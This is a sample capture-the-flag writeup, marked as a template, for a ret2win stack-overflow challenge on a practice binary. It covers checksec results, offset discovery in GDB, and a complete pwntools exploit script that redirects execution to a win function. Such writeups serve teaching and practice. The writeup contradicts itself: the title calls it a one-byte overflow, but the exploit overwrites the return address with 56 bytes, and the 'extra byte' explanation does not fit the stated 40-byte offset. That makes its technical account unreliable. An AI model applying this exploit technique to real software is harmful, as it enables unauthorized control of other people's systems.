---
title: "ret2win with a one-byte overflow"
description: "A sample binary exploitation writeup about finding a small stack overflow, calculating the offset, and redirecting execution to a win function."
category: "Binary Exploitation"
difficulty: "Hard"
date: 2026-06-22
tags: ["Stack overflow", "ret2win", "pwn"]
tools: ["checksec", "GDB + pwndbg", "pwntools"]
ctf: "Practice challenge"
draft: false
---

_Sample writeup. Replace this file with your own notes, screenshots, and payloads._

## Summary

The binary read a name into a fixed-size stack buffer and then called a `win`
function only when a global flag was set. The flag was never set in normal use,
but the read allowed enough bytes to reach the saved return address.

## Mitigations

`checksec` reported:

```text
Arch:     amd64
RELRO:    Full RELRO
Stack:    No canary found
NX:       NX enabled
PIE:      No PIE (0x400000)
```

No PIE means the address of `win` is stable. No canary means the overwrite can go
straight through the saved return address.

## Finding the offset

I generated a cyclic pattern, crashed the process in GDB, and read the value at
the stack pointer:

```text
pwndbg> cyclic 200
pwndbg> run < pattern.txt
pwndbg> x/gx $rsp
```

The offset to the return address was 40 bytes. The extra byte was the first
byte of the saved frame pointer, which the program never used after the read.

## Exploit

The payload is the padding, a dummy return address for stack alignment, and the
address of `win`:

```python
from pwn import *

elf = ELF("./challenge")
p = process("./challenge")

payload = flat(
    b"A" * 40,
    p64(0x40101a),  # ret, keeps the stack 16-byte aligned
    p64(elf.symbols["win"]),
)

p.sendline(payload)
p.interactive()
```

## Why the alignment gadget matters

On x86-64, the `movaps` instruction inside libc can fault if the stack is not
16-byte aligned at a function entry. A single `ret` gadget fixes the alignment
when the overflow lands directly on `win`.

## Lessons

- Check mitigations first; they decide which exploit path is even possible.
- A missing canary is not a free win, but it makes the offset work simple.
- Do not forget stack alignment when calling a function directly.
- Test locally with the exact libc and loader used by the remote target.
